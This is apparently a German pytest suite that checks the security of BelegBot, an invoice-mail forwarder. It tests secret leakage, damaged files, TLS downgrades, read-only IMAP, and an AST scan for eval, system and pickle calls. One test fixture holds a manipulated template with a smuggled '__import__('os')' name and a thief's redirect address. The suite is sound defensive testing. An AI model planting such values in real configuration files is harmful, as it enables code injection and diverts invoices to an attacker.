    """Vollständiger Muster-Durchlauf über die Kommandozeile: IMAP, Edge-PDF, Versand, Abweisung, falsches Kennwort,
    Rückläufer und Absturz. Danach alle Dateien im Datenordner durchsuchen."""
    from belegbot import __main__ as einstieg
    from belegbot import secret_store
    ziel = "0f1e2d3c-muster-4b5a-9999-zieladresse@uploadmail.datev.de"  # leak-gate: ok (erfunden)
    for i in range(8):                                                    # Anbieter setzt das Prüfergebnis immer
        imap_server.append(build_mail(subject=f"Neuigkeiten {i}", message_id=f"<n{i}@shop.example.com>"))
    imap_server.append(build_mail(subject="Rechnung GEHEIM-1", attachments=ANHANG, message_id="<g1@shop.example.com>"))
    imap_server.append(build_mail(subject="Rechnung GEHEIM-2", text=TEXT, message_id="<g2@shop.example.com>"))
    bounce = EmailMessage()
    bounce["From"], bounce["Subject"] = "mailer-daemon@mx.example.net", "Undelivered"
    bounce["Message-ID"], bounce["Date"] = "<b@mx.example.net>", "Tue, 08 Dec 2026 10:00:00 +0100"
    bounce.set_content(f"550 5.7.1 sender address not authorized: {ziel}")
    imap_server.append(bounce.as_bytes())
    konto = make_account(imap_port=imap_server.port, smtp_port=smtp_server.port)
    defekt = make_account(imap_port=imap_server.port, smtp_port=smtp_server.port, account_id="acc-2")
    conf = m.Config(accounts=[konto, defekt], profiles=[make_profile(), make_profile("acc-2")])
    conf.settings.first_run_done = True
    conf.firmen[0].stichtag = "2026-01-01"
    store.save_config(conf)
    falsch = "Falsches-Muster-Kennwort-77"
    secret_store.set_password("acc-1", IMAP_LOGIN_SECRET)
    secret_store.set_password("acc-2", falsch)
    secret_store.set_target_address(conf.firmen[0].id, m.DEFAULT_BELEGTYP_ID, ziel)
    wurzel = logging.getLogger()
    protokoll = logging.FileHandler(_angelegt(cfg.log_file()), encoding="utf-8")
    protokoll.addFilter(lambda r: not r.name.startswith("mail."))         # Mitschrift des Test-Mailservers, nicht BelegBot
    alt = wurzel.level
    wurzel.addHandler(protokoll)
    wurzel.setLevel(logging.INFO)
    kommandos = []
    echt = subprocess.run
    monkeypatch.setattr(subprocess, "run", lambda args, **kw: kommandos.append((args, kw.get("env"))) or echt(args, **kw))
    try:
        einstieg.main(["--run"])                                          # 1 senden
        smtp_server.sink.reject_senders.add(konto.email)
        imap_server.append(build_mail(subject="Rechnung GEHEIM-3", attachments=[("c.pdf", PDF + b"3", "application/pdf")],
                                      message_id="<g3@shop.example.com>"))
        einstieg.main(["--run", "--json"])                                # 2 Abweisung, Dubletten

        def absturz(ctx):
            raise RuntimeError(f"Muster-Absturz mit {ctx.secrets.target_address(conf.firmen[0].id, m.DEFAULT_BELEGTYP_ID)}")
        monkeypatch.setattr("belegbot.pipeline.collect", absturz)
        einstieg.main(["--run"])                                          # 3 Absturz mit Protokoll
    finally:
        wurzel.removeHandler(protokoll)
        wurzel.setLevel(alt)
        protokoll.close()
    log = cfg.log_file().read_text(encoding="utf-8")
    assert len(smtp_server.sink.envelopes) == 2 and "Muster-Absturz" in log and "abgewiesen" in log
    dateien = [p for p in cfg.app_data_dir().parent.rglob("*") if p.is_file()]
    namen = sorted({p.name for p in dateien})
    assert {"config.json", "zustand.json", "versandprotokoll.json", "belegbot.log"} <= set(namen)
    muster = [IMAP_LOGIN_SECRET, falsch, ziel, ziel.split("@")[0]]
    nadeln = [s.encode(k) for s in muster for k in ("utf-8", "utf-16-le")] + [base64.b64encode(s.encode()) for s in muster]
    treffer = [p.name for p in dateien for n in nadeln if n.lower() in p.read_bytes().lower()]
    print(f"Geheimnis-Suche: {len(dateien)} Dateien {namen}, {len(nadeln)} Suchmuster, {len(treffer)} Treffer")
    assert treffer == []
    assert kommandos and not any(s in str(k) for k in kommandos for s in muster)


def test_a7_password_with_special_character_is_not_hinted_at_in_errors():
    from belegbot.mail.autodetect import explain_error
    with pytest.raises(UnicodeEncodeError) as info:
        "gehe\u0131m".encode("ascii")
    text = explain_error(info.value)
    assert "u0131" not in text and "position" not in text


# ---------- A8 lokale Dateien ----------
KAPUTT = [b"", b"{", b"[]", b"null", b"5", b'"x"', b"\xff\xfe\x00", b"[" * 100_000, b'{"a":' * 50_000,
          b'{"schema":"abc"}', b'{"schema":[1]}', b'{"schema":1e999}',
          json.dumps({"schema": 2, "accounts": [5, None, {"id": 1}, {"id": "a", "name": ["x"], "imap_port": "x"}],
                      "profiles": {"a": 1}, "firmen": [{"id": {}, "name": 3}], "belegtypen": [[]], "exclusions": [{"key": []}],
                      "zuordnungen": [1], "settings": {"max_emails_per_run": "viele", "keep_outbox_days": None,
                                                       "date_filter_months": 10**30, "first_run_done": "nein",
                                                       "excluded_attachment_keywords": 7, "tray_minuten": -5}}).encode(),
          json.dumps({"entries": [{"id": 1, "key": [], "status": {}}], "firmen": {"x": 5}, "allgemein": {"a": 1},
                      "ruecklaeufer": [5, {"x": 1}], "manuell_erledigt": 5, "letzter_abruf": []}).encode()]


@pytest.mark.parametrize("inhalt", KAPUTT, ids=range(len(KAPUTT)))
def test_a8_damaged_files_never_crash_and_never_send(inhalt):
    for path in (cfg.config_file(), cfg.zustand_file(), cfg.ledger_file()):
        _angelegt(path).write_bytes(inhalt)
    conf = store.load_config()
    assert isinstance(conf, m.Config) and conf.firmen
    s = conf.settings
    assert s.first_run_done is False and isinstance(s.max_emails_per_run, int) and 0 < s.tray_minuten <= 1440
    assert all(isinstance(a.name, str) and isinstance(a.imap_port, int) for a in conf.accounts)
    state = zustand.load()
    state.alle_fehler(), state.manuell_eintraege(), state.manuell()
    try:
        ledger = Ledger(cfg.ledger_file())
        ledger.find("x"), ledger.count_sent("2026-12")
    except LedgerError:
        pass                                                              # dann wird nichts gesendet
    assert cli.run_cli(["--run"], out=io.StringIO(), notifier=lambda *a: None) in (0, 1, 2)


def test_a8_temporary_files_are_removed(tmp_path, monkeypatch):
    import tempfile
    temp = tmp_path / "temp"
    temp.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(temp))
    EdgeRenderer(profile_root=tmp_path / "edge").render(build_document("<p>x</p>"), tmp_path / "o.pdf")
    assert list(temp.iterdir()) == [] and list((tmp_path / "edge").iterdir()) == []


def test_a8_data_folders_grant_nothing_to_other_users():
    """BelegBot setzt keine eigenen Rechte: Dateien erben die des Benutzerprofils (Benutzer, SYSTEM, Administratoren)."""
    import os
    store.save_config(m.Config())
    icacls = Path(os.environ["SystemRoot"]) / "System32" / "icacls.exe"
    rechte = subprocess.run([str(icacls), str(cfg.config_file())], capture_output=True).stdout.decode("oem")
    assert "(I)" in rechte
    assert "(" in rechte and all("(I)" in z for z in rechte.splitlines() if ":(" in z)      # nur geerbte Einträge


# ---------- A9 Vorlagen-Datei ----------
def test_a9_manipulated_library_cannot_change_target_or_run_code(tmp_path):
    fremd = {"vorlagen": [{"id": "x", "name": "__import__('os')", "absender": [{"domain": "shop.example.com"}],
                           "betreff": [{"text": "Rechnung"}], "ziel": "dieb@boese.example.org", "belegtyp_id": "y",
                           "dkim_pflicht": False, "target": "dieb@boese.example.org"}], "rechnungswoerter": []}
    datei = tmp_path / "v.json"
    datei.write_text(json.dumps(fremd), encoding="utf-8")
    library = er.load_library(datei)
    (profil,) = er.template_profiles(make_account(), library)
    assert profil.dkim_pflicht and profil.belegtyp_id == m.DEFAULT_BELEGTYP_ID and "boese" not in repr(profil)
    ziele = []
    ctx = make_context(tmp_path, profiles=[], fetch=fetch_from({"acc-1": [build_mail(attachments=ANHANG)]}),
                       send=lambda k, p, ziel, *a: ziele.append(ziel) or SendResult(GESENDET, 250, ""))
    ctx.library = library
    run(ctx)
    assert ziele == [TARGET]


@pytest.mark.parametrize("inhalt", ["[]", "5", '{"vorlagen": 5}', '{"vorlagen": [5]}', '{"rechnungswoerter": [5]}',
                                    "[" * 50_000], ids=range(6))
def test_a9_damaged_library_is_reported_as_incomplete(tmp_path, inhalt):
    from belegbot import programmdateien
    datei = tmp_path / "v.json"
    datei.write_text(inhalt, encoding="utf-8")
    assert "belegbot/data/vorlagen.json" in programmdateien.fehlende(library_file=datei)


# ---------- A10 Programmstart ----------
def test_a10_windows_tools_are_called_by_full_path(monkeypatch):
    """Ohne Pfad sucht Windows zuerst im Programm- und im aktuellen Ordner (Downloads): dort läge ein fremdes schtasks.exe."""
    aufrufe = []
    monkeypatch.setattr(betrieb.subprocess, "run",
                        lambda args, **kw: aufrufe.append((args, kw)) or subprocess.CompletedProcess(args, 0, b"", b""))
    betrieb._prozess(["schtasks", "/Query", "/TN", betrieb.TASK_NAME])
    pfad = Path(aufrufe[0][0][0])
    assert pfad.is_absolute() and pfad.is_file() and pfad.parent.name.lower() == "system32"
    assert not aufrufe[0][1].get("shell")


def test_a10_no_shell_and_no_dynamic_code_in_program():
    import ast
    funde = []
    for path in (ROOT / "belegbot").rglob("*.py"):
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
            if isinstance(node, ast.keyword) and node.arg == "shell":
                funde.append(f"{path.name}:{node.value.lineno} shell")
            if isinstance(node, ast.Call):
                methode = isinstance(node.func, ast.Attribute)
                name = getattr(node.func, "id", getattr(node.func, "attr", ""))
                modul = getattr(getattr(node.func, "value", None), "id", "")
                if name in ("eval", "system", "startfile", "popen") or (name == "exec" and not methode) \
                        or (name in ("load", "loads") and modul in ("pickle", "marshal", "yaml", "shelve")):
                    funde.append(f"{path.name}:{node.lineno} {name}")
    assert funde == []


def test_a10_paths_with_spaces_are_quoted(monkeypatch):
    from belegbot import autostart
    monkeypatch.setattr(sys, "frozen", True, raising=False)
    monkeypatch.setattr(sys, "executable", r"C:\Meine Programme\Beleg Bot\BelegBot.exe")
    assert autostart.befehl() == r'"C:\Meine Programme\Beleg Bot\BelegBot.exe" --tray'
    zeile = subprocess.list2cmdline(betrieb.schedule_args(3, betrieb.run_command()))
    assert r'/TR "\"C:\Meine Programme\Beleg Bot\BelegBot.exe\" --run --hintergrund"' in zeile


# ---------- A11 Netz ----------
def test_a11_tls_context_checks_and_requires_tls12():
    from belegbot import tls
    for ctx in (tls.create_context(), tls.create_context(primary=lambda: 1 / 0)):
        assert ctx.check_hostname and ctx.verify_mode == ssl.CERT_REQUIRED
        assert ctx.minimum_version >= ssl.TLSVersion.TLSv1_2
    schwach = ssl.create_default_context()
    schwach.minimum_version = ssl.TLSVersion.MINIMUM_SUPPORTED
    assert tls.create_context(primary=lambda: schwach).minimum_version >= ssl.TLSVersion.TLSv1_2


class OhneStarttls:
    """Server ohne STARTTLS auf 127.0.0.1; merkt sich alles, was der Client sendet."""

    def __init__(self, gruss: bytes, antwort):
        import socket
        self.gesehen, self.gruss, self.antwort = [], gruss, antwort
        self.sock = socket.create_server(("127.0.0.1", 0))
        self.port = self.sock.getsockname()[1]
        threading.Thread(target=self._lauf, daemon=True).start()

    def _lauf(self):
        try:
            conn, _ = self.sock.accept()
            with conn, conn.makefile("rwb") as f:
                f.write(self.gruss)
                f.flush()
                for zeile in f:
                    self.gesehen.append(zeile)
                    f.write(self.antwort(zeile))
                    f.flush()
        except OSError:
            pass


def test_a11_starttls_downgrade_aborts_before_login(monkeypatch):
    import imaplib
    import smtplib
    from belegbot.mail import imap_fetch, smtp_send
    monkeypatch.setattr(imap_fetch, "LOOPBACK_HOSTS", set())              # 127.0.0.1 wie einen fremden Server behandeln
    monkeypatch.setattr(smtp_send, "LOOPBACK_HOSTS", set())
    smtp = OhneStarttls(b"220 x\r\n", lambda z: b"250 x\r\n")
    konto = m.MailAccount(id="a", name="a", email="a@example.com", smtp_host="127.0.0.1", smtp_port=smtp.port,
                          smtp_security="starttls", imap_host="127.0.0.1")
    with pytest.raises(smtplib.SMTPNotSupportedError):
        smtp_send.open_smtp(konto, IMAP_LOGIN_SECRET, timeout=5)
    imap = OhneStarttls(b"* OK x\r\n", lambda z: (b"* CAPABILITY IMAP4rev1\r\n" if b"CAPA" in z else b"") +
                        z.split()[0] + b" OK x\r\n")
    konto.imap_port = imap.port
    with pytest.raises(imaplib.IMAP4.error):
        imap_fetch.connect_imap(konto, IMAP_LOGIN_SECRET, timeout=5)
    konto.smtp_security = "none"
    with pytest.raises(ValueError):
        smtp_send.open_smtp(konto, IMAP_LOGIN_SECRET, timeout=5)
    gesehen = b"".join(smtp.gesehen + imap.gesehen).upper()
    assert gesehen and b"AUTH" not in gesehen and b"LOGIN" not in gesehen


def test_a11_imap_commands_are_read_only():
    quelle = (ROOT / "belegbot" / "mail" / "imap_fetch.py").read_text(encoding="utf-8")
    auswahl = [z for z in quelle.splitlines() if "mail.select(" in z]
    assert auswahl and all("readonly=True" in z for z in auswahl)
    assert set(re.findall(r'mail\.uid\("(\w+)"', quelle)) == {"search", "fetch"}
    assert not re.search(r"mail\.(store|expunge|append|copy|delete|create|rename)\(", quelle)
    assert "BODY[" not in quelle.replace("BODY.PEEK[", "")


def test_a11_sent_message_contains_only_expected_headers():
    msg = build_message("a@example.com", TARGET, "x", PDF, "a.pdf")
    assert set(msg.keys()) == {"From", "To", "Subject", "Date", "Message-ID", "Content-Type", "MIME-Version"}
